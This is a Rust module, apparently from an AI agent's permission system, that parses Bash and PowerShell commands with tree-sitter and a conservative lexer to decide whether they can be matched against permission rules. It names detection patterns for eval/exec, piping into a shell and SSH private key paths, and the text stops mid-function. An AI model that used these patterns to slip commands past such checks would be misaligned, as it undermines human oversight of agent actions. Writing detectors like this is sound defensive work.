//! Parse a shell command into plain-word segments before matching permission rules.
//! Generic: it knows nothing about rules — it only says whether a command is
//! *analyzable* (plain words joined by `&&`, `||`, `;`, `|`) and, if so, its segments.
//!
//! Bash uses tree-sitter-bash for word-only command sequences (Apache-2.0), with a parse
//! budget (time + node count) and an exception for fixed sinks (`/dev/null`, `2>&1`), which
//! do not change what the command can touch.
//! Anything else — substitutions, expansions, subshells, other redirections, `eval`, syntax
//! errors, unknown nodes, an exhausted budget — is *not analyzable* and falls back to approval.
//!
//! PowerShell uses a deliberately conservative lexer on every platform (no process spawn): only
//! plain words joined by `|` / `;`; any `$`, backtick, bracket, redirection, `&`, comma, … makes
//! the command not analyzable.

use std::ops::ControlFlow;
use std::time::{Duration, Instant};

use tree_sitter::{Node, ParseOptions, Parser};

/// One plain command of a sequence. `op` joins it to the previous segment (`None` for the first).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Segment {
    pub argv: Vec<String>,
    pub op: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Parsed {
    pub analyzable: bool,
    pub reason: Option<String>,
    pub segments: Vec<Segment>,
    /// the inner script when the command was a `bash -c '<script>'` style wrapper
    pub script: Option<String>,
}

impl Parsed {
    fn no(reason: impl Into<String>) -> Self {
        Self { analyzable: false, reason: Some(reason.into()), segments: vec![], script: None }
    }
    fn no_with(reason: impl Into<String>, segments: Vec<Segment>) -> Self {
        Self { analyzable: false, reason: Some(reason.into()), segments, script: None }
    }
    fn yes(segments: Vec<Segment>) -> Self {
        Self { analyzable: true, reason: None, segments, script: None }
    }
}

#[derive(Debug, Clone, Copy)]
pub struct Budget {
    pub time: Duration,
    pub max_nodes: usize,
}

impl Default for Budget {
    fn default() -> Self {
        Self { time: Duration::from_millis(50), max_nodes: 5000 }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Shell {
    Bash,
    PowerShell,
}

pub fn parse(command: &str, shell: Shell, budget: Budget) -> Parsed {
    parse_with(command, shell, budget, &[])
}

/// [`parse`] with extra fixed-sink redirect targets (besides `/dev/null`, `&1`, `&2`) that keep a
/// command analyzable — an extension point for plugins (e.g. `/dev/stderr`, `NUL` on Windows).
pub fn parse_with(command: &str, shell: Shell, budget: Budget, sinks: &[String]) -> Parsed {
    match shell {
        Shell::Bash => parse_bash(command, budget, 0, sinks),
        Shell::PowerShell => parse_powershell(command, 0),
    }
}

/// Analyze a literal argument vector constructed from a `mare.tool.command` template using the
/// same nested-shell and wrapper rules as `parse_with`, without shell word-splitting.
pub fn parse_argv(argv: Vec<String>, shell: Shell, budget: Budget, sinks: &[String]) -> Parsed {
    if argv.is_empty() {
        return Parsed::no("no command");
    }
    let segments = vec![Segment { argv, op: None }];
    match shell {
        Shell::Bash => finalize_bash_segments(segments, budget, 0, sinks),
        Shell::PowerShell => finalize_powershell_segments(segments, 0),
    }
}

fn parse_bash_tree(src: &str, budget: Budget) -> Result<tree_sitter::Tree, &'static str> {
    let mut parser = Parser::new();
    if parser.set_language(&tree_sitter_bash::LANGUAGE.into()).is_err() {
        return Err("bash grammar unavailable");
    }
    let start = Instant::now();
    let mut over = false;
    let mut progress = |_: &tree_sitter::ParseState| {
        if start.elapsed() > budget.time {
            over = true;
            ControlFlow::Break(())
        } else {
            ControlFlow::Continue(())
        }
    };
    let bytes = src.as_bytes();
    parser
        .parse_with_options(
            &mut |i, _| if i < bytes.len() { &bytes[i..] } else { &[] },
            None,
            Some(ParseOptions::new().progress_callback(&mut progress)),
        )
        .ok_or(if over { "parse budget exceeded (time)" } else { "parse aborted" })
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LiteralPath {
    pub path: String,
    pub cwd: Option<String>,
}

#[derive(Debug, Clone)]
struct CandidateWord {
    text: String,
    quoted_tilde_offsets: Vec<usize>,
    cwd: Option<String>,
}

impl CandidateWord {
    fn unquoted(text: String, cwd: Option<String>) -> Self {
        Self { text, quoted_tilde_offsets: Vec::new(), cwd }
    }
}

#[derive(Clone)]
struct CwdState {
    cur: Option<String>,
    prev: Option<String>,
    stack: Vec<Option<String>>,
}

impl CwdState {
    fn new(cwd: Option<&str>) -> Self {
        Self { cur: cwd.map(str::to_owned), prev: None, stack: Vec::new() }
    }
}

fn is_abs_path(p: &str) -> bool {
    if p.starts_with('/') {
        return true;
    }
    if cfg!(windows) {
        let b = p.as_bytes();
        return (b.len() >= 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && matches!(b[2], b'/' | b'\\'))
            || p.starts_with("\\\\")
            || p.starts_with("//");
    }
    false
}

fn join_paths(base: &str, rel: &str) -> String {
    if base.is_empty() {
        return rel.to_owned();
    }
    let has_sep = base.ends_with('/') || (cfg!(windows) && base.ends_with('\\'));
    if has_sep { format!("{base}{rel}") } else { format!("{base}/{rel}") }
}

fn lexical_normalize_str(p: &str) -> String {
    let norm = mare_shared::paths::lexical(std::path::Path::new(p));
    let s = norm.to_string_lossy();
    if s.is_empty() { ".".to_owned() } else { s.into_owned() }
}

fn lexical_join_opt(base: &str, rel: &str) -> Option<String> {
    if !is_abs_path(base) {
        let mut depth = 0i32;
        for c in std::path::Path::new(base).components() {
            match c {
                std::path::Component::Normal(_) => depth += 1,
                std::path::Component::ParentDir => depth -= 1,
                _ => {}
            }
        }
        for c in std::path::Path::new(rel).components() {
            match c {
                std::path::Component::Normal(_) => depth += 1,
                std::path::Component::ParentDir => {
                    depth -= 1;
                    if depth < 0 {
                        return None;
                    }
                }
                _ => {}
            }
        }
    }
    Some(lexical_normalize_str(&join_paths(base, rel)))
}

fn split_tilde_target(p: &str) -> Option<(&str, Option<&str>)> {
    let rest = p.strip_prefix('~')?;
    let sep = rest.find(['/', '\\']).filter(|&i| rest.as_bytes()[i] == b'/' || cfg!(windows));
    match sep {
        Some(i) => Some((&rest[..i], (!rest[i + 1..].is_empty()).then_some(&rest[i + 1..]))),
        None => Some((rest, None)),
    }
}

fn resolve_cd_target(target: &CandidateWord, state: &CwdState, home: Option<&str>) -> Option<String> {
    let quoted_tilde = target.text.starts_with('~') && target.quoted_tilde_offsets.contains(&0);
    let raw = if quoted_tilde { format!("./{}", target.text) } else { target.text.clone() };
    if !quoted_tilde && let Some((prefix, tail)) = split_tilde_target(&raw) {
        return match prefix {
            "" => {
                let h = home?;
                match tail {
                    Some(t) => lexical_join_opt(h, t),
                    None => Some(lexical_normalize_str(h)),
                }
            }
            "+" => {
                let cur = state.cur.as_deref()?;
                match tail {
                    Some(t) => lexical_join_opt(cur, t),
                    None => Some(cur.to_owned()),
                }
            }
            "-" => {
                let prev = state.prev.as_deref()?;
                match tail {
                    Some(t) => lexical_join_opt(prev, t),
                    None => Some(prev.to_owned()),
                }
            }
            _ => None,
        };
    }
    if is_abs_path(&raw) {
        return Some(lexical_normalize_str(&raw));
    }
    let base = state.cur.as_deref()?;
    lexical_join_opt(base, &raw)
}

fn apply_bash_cd(words: &[Option<CandidateWord>], has_var_assign: bool, state: &mut CwdState, home: Option<&str>) {
    let mut idx = 0;
    if words.get(idx).and_then(|w| w.as_ref()).is_some_and(|w| w.text == "builtin") {
        idx += 1;
    } else if words.get(idx).and_then(|w| w.as_ref()).is_some_and(|w| w.text == "command") {
        let next_is_lookup = words
            .get(idx + 1)
            .and_then(|w| w.as_ref())
            .is_some_and(|w| w.text.starts_with('-') && w.text != "--" && w.text.contains(['v', 'V']));
        if !next_is_lookup {
            idx += 1;
            if words.get(idx).and_then(|w| w.as_ref()).is_some_and(|w| w.text == "-p") {
                idx += 1;
            }
            if words.get(idx).and_then(|w| w.as_ref()).is_some_and(|w| w.text == "--") {
                idx += 1;
            }
        }
    }
    let Some(cmd) = words.get(idx).and_then(|w| w.as_ref()).map(|w| w.text.as_str()) else {
        return;
    };
    if !matches!(cmd, "cd" | "pushd" | "popd") {
        return;
    }
    if has_var_assign {
        state.prev = state.cur.take();
        state.cur = None;
        return;
    }
    let rest = &words[idx + 1..];
    match cmd {
        "cd" => {
            let mut target: Option<&Option<CandidateWord>> = None;
            let mut stop_flags = false;
            for arg in rest {
                match arg {
                    Some(w) if !stop_flags && w.text == "--" => stop_flags = true,
                    Some(w) if !stop_flags && matches!(w.text.as_str(), "-L" | "-P" | "-e" | "-@") => {}
                    _ => {
                        target = Some(arg);
                        break;
                    }
                }
            }
            match target {
                None => {
                    state.prev = state.cur.clone();
                    state.cur = home.map(lexical_normalize_str);
                }
                Some(None) => {
                    state.prev = state.cur.clone();
                    state.cur = None;
                }
                Some(Some(w)) if w.text == "-" => {
                    let next = state.prev.clone();
                    state.prev = state.cur.clone();
                    state.cur = next;
                }
                Some(Some(w)) => {
                    let next = resolve_cd_target(w, state, home);
                    state.prev = state.cur.clone();
                    state.cur = next;
                }
            }
        }
        "pushd" => {
            let mut target: Option<&Option<CandidateWord>> = None;
            let mut stop_flags = false;
            for arg in rest {
                match arg {
                    Some(w) if !stop_flags && w.text == "--" => stop_flags = true,
                    Some(w) if !stop_flags && w.text == "-n" => {}
                    _ => {
                        target = Some(arg);
                        break;
                    }
                }
            }
            match target {
                None => {
                    if let Some(top) = state.stack.last_mut() {
                        std::mem::swap(&mut state.cur, top);
                        state.prev = top.clone();
                    }
                }
                Some(None) => {
                    state.stack.push(state.cur.clone());
                    state.prev = state.cur.clone();
                    state.cur = None;
                }
                Some(Some(w))
                    if (w.text.starts_with('+') || w.text.starts_with('-'))
                        && w.text.len() > 1
                        && w.text[1..].bytes().all(|b| b.is_ascii_digit()) =>
                {
                    state.prev = state.cur.clone();
                    state.cur = None;
                }
                Some(Some(w)) => {
                    let next = resolve_cd_target(w, state, home);
                    state.stack.push(state.cur.clone());
                    state.prev = state.cur.clone();
                    state.cur = next;
                }
            }
        }
        "popd" => {
            let mut has_numeric = false;
            for arg in rest {
                match arg {
                    Some(w) if w.text == "-n" || w.text == "--" => {}
                    Some(w)
                        if (w.text.starts_with('+') || w.text.starts_with('-'))
                            && w.text.len() > 1
                            && w.text[1..].bytes().all(|b| b.is_ascii_digit()) =>
                    {
                        has_numeric = true;
                        break;
                    }
                    None => {
                        has_numeric = true;
                        break;
                    }
                    _ => break,
                }
            }
            if has_numeric {
                state.prev = state.cur.clone();
                state.cur = None;
            } else if let Some(popped) = state.stack.pop() {
                state.prev = state.cur.clone();
                state.cur = popped;
            }
        }
        _ => {}
    }
}

fn collect_redirect_candidates(node: Node, src: &str, cwd: &Option<String>, words: &mut Vec<CandidateWord>) {
    let mut cursor = node.walk();
    for child in node.named_children(&mut cursor) {
        if let Some(mut w) = candidate_literal(child, src) {
            w.cwd = cwd.clone();
            words.push(w);
        }
    }
}

#[allow(clippy::too_many_arguments)]
fn walk_bash_candidates(
    node: Node,
    src: &str,
    max_nodes: usize,
    visited: &mut usize,
    exhausted: &mut bool,
    state: &mut CwdState,
    home: Option<&str>,
    words: &mut Vec<CandidateWord>,
) {
    *visited += 1;
    if *visited > max_nodes {
        *exhausted = true;
        return;
    }
    match node.kind() {
        "command_substitution"
        | "process_substitution"
        | "heredoc_body"
        | "heredoc_start"
        | "heredoc_end"
        | "heredoc_content"
        | "herestring_redirect" => {}
        "subshell" => {
            let saved = state.clone();
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                walk_bash_candidates(child, src, max_nodes, visited, exhausted, state, home, words);
                if *exhausted {
                    break;
                }
            }
            *state = saved;
        }
        "pipeline" => {
            let entry = state.clone();
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                *state = entry.clone();
                walk_bash_candidates(child, src, max_nodes, visited, exhausted, state, home, words);
                if *exhausted {
                    break;
                }
            }
            *state = entry;
        }
        "if_statement" | "while_statement" | "for_statement" | "c_style_for_statement" | "case_statement" => {
            let before = state.cur.clone();
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                walk_bash_candidates(child, src, max_nodes, visited, exhausted, state, home, words);
                if *exhausted {
                    break;
                }
            }
            if state.cur != before {
                state.cur = None;
            }
        }
        "file_redirect" => {
            collect_redirect_candidates(node, src, &state.cur, words);
        }
        "command" => {
            let mut cmd_words: Vec<Option<CandidateWord>> = Vec::new();
            let mut has_var_assign = false;
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                match child.kind() {
                    "file_redirect" => {
                        collect_redirect_candidates(child, src, &state.cur, words);
                    }
                    "variable_assignment" => {
                        has_var_assign = true;
                    }
                    "command_name" => {
                        let target = child.named_child(0);
                        let lit = target.and_then(|n| candidate_literal(n, src)).map(|mut w| {
                            w.cwd = state.cur.clone();
                            w
                        });
                        if let Some(ref w) = lit {
                            words.push(w.clone());
                        }
                        cmd_words.push(lit);
                    }
                    _ => {
                        let lit = candidate_literal(child, src).map(|mut w| {
                            w.cwd = state.cur.clone();
                            w
                        });
                        if let Some(ref w) = lit {
                            words.push(w.clone());
                        }
                        cmd_words.push(lit);
                    }
                }
            }
            apply_bash_cd(&cmd_words, has_var_assign, state, home);
        }
        _ => {
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                walk_bash_candidates(child, src, max_nodes, visited, exhausted, state, home, words);
                if *exhausted {
                    break;
                }
            }
        }
    }
}

/// Literal argv candidates with per-path effective cwd for advisory path checks. Dynamic words are
/// never expanded or represented as complete paths; finding none is not evidence that the script
/// is safe. When a command's effective cwd cannot be determined statically, `cwd` is `None`.
pub fn literal_candidates_with_cwd(
    src: &str,
    shell: Shell,
    budget: Budget,
    cwd: Option<&str>,
    home: Option<&str>,
) -> Vec<LiteralPath> {
    let mut words = Vec::new();
    let mut bash_ast_ok = false;
    let mut state = CwdState::new(cwd);
    if shell == Shell::Bash
        && let Ok(tree) = parse_bash_tree(src, budget)
    {
        let root = tree.root_node();
        let mut visited = 0usize;
        let mut exhausted = false;
        walk_bash_candidates(root, src, budget.max_nodes, &mut visited, &mut exhausted, &mut state, home, &mut words);
        bash_ast_ok = !root.has_error() && !exhausted;
    }
    if !bash_ast_ok {
        // An erroring/budget-exhausted Bash parse or the conservative PowerShell parser may not
        // expose segments. This lexical fallback only emits whole, statically literal words.
        let fallback_cwd = (shell == Shell::Bash).then(|| cwd.map(str::to_owned)).flatten();
        words.extend(literal_fallback(src, shell, fallback_cwd, cwd, home));
    }
    candidate_words(words)
}

/// Literal argv candidates for advisory path checks. Dynamic words are never expanded or
/// represented as complete paths; finding none is not evidence that the script is safe.
pub fn literal_candidates(src: &str, shell: Shell, budget: Budget) -> Vec<String> {
    let mut out = Vec::new();
    for entry in literal_candidates_with_cwd(src, shell, budget, None, None) {
        if !out.iter().any(|p| p == &entry.path) {
            out.push(entry.path);
        }
    }
    out
}

/// Literal arguments supplied directly as an argv template do not go through shell expansion.
pub fn literal_argv_candidates_with_cwd(argv: &[String], cwd: Option<&str>) -> Vec<LiteralPath> {
    let cwd = cwd.map(str::to_owned);
    candidate_words(
        argv.iter()
            .filter(|s| !s.contains(['$', '`', '*', '?', '[', ']']))
            .cloned()
            .map(|s| CandidateWord::unquoted(s, cwd.clone())),
    )
}

/// Literal arguments supplied directly as an argv template do not go through shell expansion.
pub fn literal_argv_candidates(argv: &[String]) -> Vec<String> {
    literal_argv_candidates_with_cwd(argv, None).into_iter().map(|p| p.path).collect()
}

fn valid_tilde_candidate(s: &str) -> bool {
    let Some(rest) = s.strip_prefix('~') else {
        return true;
    };
    let end = rest.find(['/', '\\']).filter(|&i| rest.as_bytes()[i] == b'/' || cfg!(windows)).unwrap_or(rest.len());
    let prefix = &rest[..end];
    prefix.is_empty()
        || prefix == "+"
        || prefix == "-"
        || prefix.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
}

fn attached_short_operand(word: &str) -> Option<(usize, &str)> {
    if !word.starts_with('-') || word.starts_with("--") || word.len() <= 2 {
        return None;
    }
    let rest = &word[1..];
    if let Some((flag, val)) = rest.split_once('=')
        && !flag.is_empty()
        && flag.bytes().all(|b| b.is_ascii_alphanumeric())
        && !val.is_empty()
    {
        return Some((1 + flag.len() + 1, val));
    }
    if let Some(idx) = rest.find(|c: char| c == '~' || c == '/' || c == '.' || (cfg!(windows) && c == '\\'))
        && idx >= 1
    {
        let prefix = &rest[..idx];
        let ch = rest.as_bytes()[idx];
        let max_flags = if ch == b'.' { 3 } else { 4 };
        if prefix.len() <= max_flags && prefix.bytes().all(|b| b.is_ascii_alphabetic()) {
            return Some((1 + idx, &rest[idx..]));
        }
    }
    for k in 1..=3 {
        if rest.get(..k).is_some_and(|p| p.bytes().all(|b| b.is_ascii_alphabetic())) {
            let tail = &rest[k..];
            if tail.starts_with("id_rsa") || tail.starts_with("id_ed25519") || tail.starts_with("id_ecdsa") {
                return Some((1 + k, tail));
            }
        }
    }
    None
}

fn candidate_words(words: impl IntoIterator<Item = CandidateWord>) -> Vec<LiteralPath> {
    let mut out: Vec<LiteralPath> = Vec::new();
    for word in words {
        let long_stripped =
            word.text.strip_prefix("--").and_then(|rest| rest.split_once('=')).and_then(|(opt, val)| {
                (!opt.is_empty() && opt.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_'))
                    .then_some((2 + opt.len() + 1, val))
            });
        let stripped = long_stripped.or_else(|| attached_short_operand(&word.text));
        let (offset, raw_candidate) = stripped.unwrap_or((0, word.text.as_str()));
        if raw_candidate.is_empty()
            || !valid_tilde_candidate(raw_candidate)
            || raw_candidate.contains("://")
            || (stripped.is_none() && raw_candidate.starts_with('-'))
        {
            continue;
        }
        let candidate = if raw_candidate.starts_with('~') && word.quoted_tilde_offsets.contains(&offset) {
            format!("./{raw_candidate}")
        } else {
            raw_candidate.to_owned()
        };
        let entry = LiteralPath { path: candidate, cwd: word.cwd };
        if !out.iter().any(|p| p == &entry) {
            out.push(entry);
        }
    }
    out
}

fn apply_ps_cd(seg_words: &[Option<CandidateWord>], state: &mut CwdState, home: Option<&str>) {
    let Some(cmd) = seg_words.first().and_then(|w| w.as_ref()).map(|w| w.text.to_ascii_lowercase()) else {
        return;
    };
    if !matches!(
        cmd.as_str(),
        "cd" | "chdir" | "set-location" | "sl" | "push-location" | "pushd" | "pop-location" | "popd"
    ) {
        return;
    }
    if matches!(cmd.as_str(), "pop-location" | "popd") {
        if let Some(popped) = state.stack.pop() {
            state.prev = state.cur.clone();
            state.cur = popped;
        }
        return;
    }
    let mut target: Option<&Option<CandidateWord>> = None;
    let mut i = 1;
    while i < seg_words.len() {
        match &seg_words[i] {
            Some(w) if matches!(w.text.to_ascii_lowercase().as_str(), "-path" | "-literalpath") => {
                target = seg_words.get(i + 1);
                break;
            }
            Some(w) if w.text.starts_with('-') && w.text != "-" => i += 1,
            arg => {
                target = Some(arg);
                break;
            }
        }
    }
    if let Some(t) = target {
        let next = match t {
            Some(w) => resolve_cd_target(w, state, home),
            None => None,
        };
        if matches!(cmd.as_str(), "push-location" | "pushd") {
            state.stack.push(state.cur.clone());
        }
        state.prev = state.cur.clone();
        state.cur = next;
    }
}

fn literal_fallback(
    src: &str,
    shell: Shell,
    bash_cwd: Option<String>,
    ps_initial_cwd: Option<&str>,
    home: Option<&str>,
) -> Vec<CandidateWord> {
    let mut out = Vec::new();
    let mut state = CwdState::new(ps_initial_cwd);
    let mut subshell_stack: Vec<CwdState> = Vec::new();
    let mut seg_words: Vec<Option<CandidateWord>> = Vec::new();
    let mut chars = src.chars().peekable();
    let mut word = String::new();
    let mut quoted_tilde_offsets = Vec::new();
    let mut valid = true;
    let mut quoted = None;
    let mut started = false;
    let mut seen_quoted_prefix = false;
    let flush = |out: &mut Vec<CandidateWord>,
                 seg_words: &mut Vec<Option<CandidateWord>>,
                 word: &mut String,
                 offsets: &mut Vec<usize>,
                 valid: &mut bool,
                 started: &mut bool,
                 seen_quoted: &mut bool,
                 cur_cwd: &Option<String>| {
        if *started {
            if *valid && !word.is_empty() {
                let cw = CandidateWord {
                    text: std::mem::take(word),
                    quoted_tilde_offsets: std::mem::take(offsets),
                    cwd: cur_cwd.clone(),
                };
                seg_words.push(Some(cw.clone()));
                out.push(cw);
            } else {
                seg_words.push(None);
                word.clear();
                offsets.clear();
            }
        } else {
            word.clear();
            offsets.clear();
        }
        *valid = true;
        *started = false;
        *seen_quoted = false;
    };
    let end_ps_segment = |sep: char,
                          seg_words: &mut Vec<Option<CandidateWord>>,
                          state: &mut CwdState,
                          subshell_stack: &mut Vec<CwdState>| {
        if shell == Shell::PowerShell {
            if sep != '|' && !seg_words.is_empty() {
                apply_ps_cd(seg_words, state, home);
            }
            if sep == '(' {
                subshell_stack.push(state.clone());
            } else if sep == ')'
                && let Some(saved) = subshell_stack.pop()
            {
                *state = saved;
            }
        }
        seg_words.clear();
    };
    while let Some(c) = chars.next() {
        if let Some(q) = quoted {
            if c == q {
                if shell == Shell::PowerShell && q == '\'' && chars.peek() == Some(&'\'') {
                    chars.next();
                    word.push('\'');
                } else {
                    quoted = None;
                }
            } else if q == '"' && matches!(c, '$' | '`' | '\\') {
                valid = false;
            } else {
                if c == '~' {
                    quoted_tilde_offsets.push(word.len());
                }
                word.push(c);
            }
            continue;
        }
        let cur_cwd = if shell == Shell::PowerShell { &state.cur } else { &bash_cwd };
        match c {
            '\'' | '"' => {
                quoted = Some(c);
                started = true;
                seen_quoted_prefix = true;
            }
            '<' if shell == Shell::PowerShell && chars.peek() == Some(&'#') => {
                chars.next();
                flush(
                    &mut out,
                    &mut seg_words,
                    &mut word,
                    &mut quoted_tilde_offsets,
                    &mut valid,
                    &mut started,
                    &mut seen_quoted_prefix,
                    cur_cwd,
                );
                while let Some(ch) = chars.next() {
                    if ch == '#' && chars.peek() == Some(&'>') {
                        chars.next();
                        break;
                    }
                }
            }
            c if c.is_whitespace() && c != '\n' => {
                flush(
                    &mut out,
                    &mut seg_words,
                    &mut word,
                    &mut quoted_tilde_offsets,
                    &mut valid,
                    &mut started,
                    &mut seen_quoted_prefix,
                    cur_cwd,
                );
            }
            '\n' | ';' | '|' | '&' | '(' | ')' | '<' | '>' => {
                flush(
                    &mut out,
                    &mut seg_words,
                    &mut word,
                    &mut quoted_tilde_offsets,
                    &mut valid,
                    &mut started,
                    &mut seen_quoted_prefix,
                    cur_cwd,
                );
                if matches!(c, '\n' | ';' | '|' | '&' | '(' | ')') {
                    end_ps_segment(c, &mut seg_words, &mut state, &mut subshell_stack);
                }
            }
            '#' if !started => {
                for ch in chars.by_ref() {
                    if ch == '\n' {
                        end_ps_segment('\n', &mut seg_words, &mut state, &mut subshell_stack);
                        break;
                    }
                }
            }
            '\\' if shell == Shell::Bash => {
                started = true;
                match chars.next() {
                    Some('\n') => {}
                    Some(next) => {
                        if next == '~' {
                            quoted_tilde_offsets.push(word.len());
                        }
                        word.push(next);
                    }
                    None => valid = false,
                }
            }
            '$' | '`' | '*' | '?' | '[' | ']' | '{' | '}' => {
                started = true;
                valid = false;
            }
            c => {
                started = true;
                if c == '~' && word.is_empty() && seen_quoted_prefix {
                    quoted_tilde_offsets.push(word.len());
                }
                word.push(c);
            }
        }
    }
    if quoted.is_some() {
        valid = false;
    }
    let cur_cwd = if shell == Shell::PowerShell { &state.cur } else { &bash_cwd };
    flush(
        &mut out,
        &mut seg_words,
        &mut word,
        &mut quoted_tilde_offsets,
        &mut valid,
        &mut started,
        &mut seen_quoted_prefix,
        cur_cwd,
    );
    out
}

// ---- bash ---------------------------------------------------------------------------------------

const BASH_NAMES: &[&str] = &["bash", "sh", "zsh", "dash", "ksh", "ash"];

fn is_shell_binary(name: &str) -> bool {
    BASH_NAMES.contains(&name) || PWSH_NAMES.contains(&name) || name == "cmd"
}

fn is_wrapped_shell(argv: &[String]) -> bool {
    let inner = crate::danger::unwrap_argv(argv);
    !inner.is_empty() && inner != argv && is_shell_binary(&shell_name(&inner[0]))
}

fn shell_name(argv0: &str) -> String {
    let base = argv0.rsplit(['/', '\\']).next().unwrap_or(argv0).to_ascii_lowercase();
    base.strip_suffix(".exe").unwrap_or(&base).to_string()
}

fn parse_bash(src: &str, budget: Budget, depth: u8, sinks: &[String]) -> Parsed {
    let tree = match parse_bash_tree(src, budget) {
        Ok(tree) => tree,
        Err(reason) => return Parsed::no(reason),
    };
    let root = tree.root_node();
    if root.has_error() {
        return Parsed::no("syntax error");
    }

    // walk: allow only word-only command sequences + fixed-sink redirects
    const ALLOWED: &[&str] = &[
        "program",
        "list",
        "pipeline",
        "command",
        "command_name",
        "word",
        "string",
        "string_content",
        "raw_string",
        "number",
        "concatenation",
        "redirected_statement",
        "comment",
    ];
    const OPS: &[&str] = &["&&", "||", ";", "|"];
    let mut nodes = 0usize;
    let mut stack = vec![root];
    let mut commands: Vec<Node> = vec![];
    let mut ops: Vec<(usize, String)> = vec![];
    let mut reject_reason: Option<String> = None;
    let mut has_non_sink_redirect = false;
    while let Some(node) = stack.pop() {
        nodes += 1;
        if nodes > budget.max_nodes {
            return Parsed::no("parse budget exceeded (nodes)");
        }
        let kind = node.kind();
        if node.is_named() {
            if kind == "file_redirect" {
                if !fixed_sink(node, src, sinks) {
                    has_non_sink_redirect = true;
                    if let Some(dyn_reason) = redirect_dynamic_reason(node, src) {
                        reject_reason.get_or_insert(dyn_reason);
                    }
                }
                continue; // validated (or rejected); its children are the target, not a command
            }
            if !ALLOWED.contains(&kind) {
                let backticks = kind == "command_substitution" && src[node.start_byte()..].starts_with('`');
                reject_reason.get_or_insert_with(|| if backticks { "backticks".into() } else { describe(kind) });
                continue; // don't descend into disallowed subtrees (e.g. subshell / $(...))
            }
            if kind == "command" {
                commands.push(node);
            }
        } else if OPS.contains(&kind) {
            ops.push((node.start_byte(), kind.to_string()));
        } else if !(kind == "\"" || kind == "'" || kind == "\n" || kind.trim().is_empty()) {
            reject_reason.get_or_insert_with(|| describe(kind));
            continue;
        }
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            stack.push(child);
        }
    }
    commands.sort_by_key(Node::start_byte);
    ops.sort();

    let mut segments = Vec::with_capacity(commands.len());
    let mut prev_end = 0usize;
    for cmd in &commands {
        let Some(argv) = plain_words(*cmd, src) else {
            reject_reason.get_or_insert_with(|| "non-literal word".into());
            prev_end = cmd.end_byte();
            continue;
        };
        // the operator between the previous command and this one (a newline acts like `;`)
        let op = if segments.is_empty() {
            None
        } else {
            Some(
                ops.iter()
                    .rev()
                    .find(|(at, _)| *at >= prev_end && *at < cmd.start_byte())
                    .map(|(_, o)| o.clone())
                    .unwrap_or_else(|| ";".into()),
            )
        };
        prev_end = cmd.end_byte();
        segments.push(Segment { argv, op });
    }
    if let Some(reason) = reject_reason {
        return Parsed::no_with(reason, segments);
    }
    let finalized = finalize_bash_segments(segments, budget, depth, sinks);
    if finalized.analyzable && has_non_sink_redirect {
        return Parsed::no_with("redirection", finalized.segments);
    }
    finalized
}

fn finalize_bash_segments(segments: Vec<Segment>, budget: Budget, depth: u8, sinks: &[String]) -> Parsed {
    if segments.is_empty() {
        return Parsed::no("no command");
    }
    for s in &segments {
        let name = shell_name(&s.argv[0]);
        if matches!(name.as_str(), "eval" | "exec" | "source" | ".") {
            return Parsed::no_with(format!("`{name}` runs arbitrary code"), segments);
        }
        let unwrapped = crate::danger::unwrap_argv(&s.argv);
        if let Some(inner) = unwrapped.first().map(|a| shell_name(a))
            && matches!(inner.as_str(), "eval" | "exec" | "source" | ".")
        {
            return Parsed::no_with(format!("`{inner}` runs arbitrary code"), segments);
        }
        if crate::danger::env_has_split_string(&s.argv) {
            return Parsed::no_with("`env -S` splits arguments at run time", segments);
        }
        if let Some(reason) = crate::danger::wrapper_parse_problem(&s.argv) {
            return Parsed::no_with(reason, segments);
        }
    }
    // `bash -lc '<script>'`: parse the inner script once (only when it's the whole command)
    if let Some(script) = nested_script(&segments) {
        if segments.len() != 1 || depth > 0 {
            return if depth == 0 { Parsed::no_with("nested shell", segments) } else { Parsed::no("nested shell") };
        }
        let mut inner = parse_bash(&script, budget, depth + 1, sinks);
        inner.script = Some(script);
        return inner;
    }
    if segments.iter().any(|s| is_shell_binary(&shell_name(&s.argv[0]))) {
        // Any bare shell (`echo ... | sh`) or shell with extra flags/scripts is opaque to rules.
        return Parsed::no_with("nested shell", segments);
    }
    // a shell behind a command wrapper (`env sh -c '…'`, `nohup bash -c '…'`, `timeout 5 sh -c`,
    // `busybox sh -c`): its script runs too, but no rule sees inside it — not analyzable, while
    // keeping outer segments so a definite `forbidden` segment still denies (PERM-ESCAPE-b)
    if segments.iter().any(|s| is_wrapped_shell(&s.argv)) {
        return Parsed::no_with("shell behind a command wrapper", segments);
    }
    Parsed::yes(segments)
}

fn nested_script(segments: &[Segment]) -> Option<String> {
    segments.iter().find_map(|s| match s.argv.as_slice() {
        [sh, flag, script]
            if BASH_NAMES.contains(&shell_name(sh).as_str()) && matches!(flag.as_str(), "-c" | "-lc") =>
        {
            Some(script.clone())
        }
        _ => None,
    })
}

/// `> /dev/null`, `2>/dev/null`, `&>/dev/null`, `2>&1`, `1>&2`: the redirection can't write
/// anywhere meaningful, so it doesn't change what the command can touch (such commands remain
/// matchable).
fn fixed_sink(node: Node, src: &str, extra: &[String]) -> bool {
    let text = node.utf8_text(src.as_bytes()).unwrap_or("");
    let t: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    let target = t.trim_start_matches(|c: char| c.is_ascii_digit() || c == '&');
    let Some(rest) = target.strip_prefix(">>").or_else(|| target.strip_prefix('>')) else {
        return false;
    };
    rest == "/dev/null" || matches!(rest, "&1" | "&2") || extra.iter().any(|e| e == rest)
}

/// If a `file_redirect` destination contains any dynamic or non-literal shell syntax (e.g.
/// `> $(cmd)`, `> $VAR`, `` > `cmd` ``), return its reason so the command is treated as opaque
/// rather than a plain literal redirection.
fn redirect_dynamic_reason(node: Node, src: &str) -> Option<String> {
    let mut cursor = node.walk();
    for child in node.named_children(&mut cursor) {
        match child.kind() {
            "file_descriptor" | "number" => {}
